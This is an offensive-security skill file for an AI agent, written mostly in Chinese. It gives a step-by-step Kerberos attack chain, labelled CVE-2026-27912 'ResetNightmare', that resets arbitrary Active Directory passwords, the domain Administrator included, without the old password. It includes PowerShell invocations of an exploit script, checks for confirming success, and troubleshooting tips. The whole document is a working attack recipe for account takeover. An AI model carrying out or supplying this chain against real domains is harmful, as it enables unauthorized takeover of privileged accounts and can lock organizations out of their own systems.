---
name: resetnightmare-kerberos-pwd-reset
aliases: ["域内想直接改别人密码", "不用旧密码重置域账号", "强制改域用户口令", "拿到域管改别人的密"]
description: Use when 域内要重置任意账号口令（无需旧口令）。 口语：域内想直接改别人密码
version: 1.0.0
tags: [resetnightmare, kerberos, changepw, kadmin, upn, userprincipalname, nt-enterprise, samaccountname, active-directory, ad, dc, password-reset, account-takeover, cve-2026-27912, 27912, genericwrite]
---

# ResetNightmare — Kerberos 改任意账号口令（CVE-2026-27912）

**不需要旧口令，不需要 DA。** 需要未打补丁的 DC + 能给自己账号写 UPN。

## 前置（二选一）

```
A. 你已控制一个账号，且对其有写 userPrincipalName 的权限（通常自己的账号就有）
B. 你能在任意 OU 创建用户或计算机
   → 创建者对新建对象自动拥有 GenericWrite → 等同 A
```

## 六步链

```
1. 拿一个能写 UPN 的账号（或用 -CreateNewPath 直接建一个）
2. 把自己账号的 UPN 改成目标的 sAMAccountName，例如 "Administrator"
3. 用 name type = NT-ENTERPRISE 请求 "Administrator" 的 TGT，SPN = kadmin/changepw
4. 清掉自己的 UPN（此时只有目标身上带着解析到你自己的 UPN）
5. 用手里那个 TGT 执行 Change Password 重置 "Administrator" 口令，全程不知道旧值
6. 用新口令认证
```

**用户账号和计算机账号都能打。**

## 执行

```powershell
# 本地 PoC
# TGSEC-Qtzuu/domains/0day-exploits/active-directory/CVE-2026-27912-ResetNightmare/
#   ResetNightmare.ps1
#   pipeline-config/

# 建新账号 + 完整链 + 自动清场
.\ResetNightmare.ps1 -TargetUser Administrator -CreateNewPath

# 用已有账号（已有 UPN 写权限）
.\ResetNightmare.ps1 -TargetUser Administrator -OwnUser <YOUR_ACCOUNT>

# 指定 DC
.\ResetNightmare.ps1 -TargetUser Administrator -DomainController dc01.corp.local
```

## 判据

- **L1**：拿到 `kadmin/changepw` 的 TGT（`klist` 里有该 SPN）→ 上半链成立
- **L2**：Change Password 返回成功 → 目标口令已改 → 直接 `runas /netonly` 或 nxc 验证
- **L3（静默）**：目标口令被改后原用户会登录失败，**这是不可逆痕迹**，会引起告警

## 坑

- **UPN 冲突**：如果目标本身已经有 UPN，你设同名 UPN 会被拒（唯一性约束）。
  解法：先用 `-CreateNewPath` 建新对象，或挑一个没 UPN 的目标。
- `NT-ENTERPRISE` 这个 name type 是关键，普通 `NT-PRINCIPAL` 拿不到 `kadmin/changepw` 的票。
- 第 4 步清 UPN 不能省 —— 不清的话 DC 解析到你自己的 UPN，Change Password 作用在你自己身上。
- 打完必须把目标口令改回（若已备份 hash 则用 `--khunt` 或 DSRM 恢复），否则锁死业务。
  脚本有 `-RestorePassword` 参数的话用上。
- 只对**未打补丁的 DC** 有效。补丁后 UPN 解析会二次校验。

## 关联

`m365-entra-attack`、`ntlm-relay-coercion`、`ldap-same-record-relay`、`infra-credential-replay`。
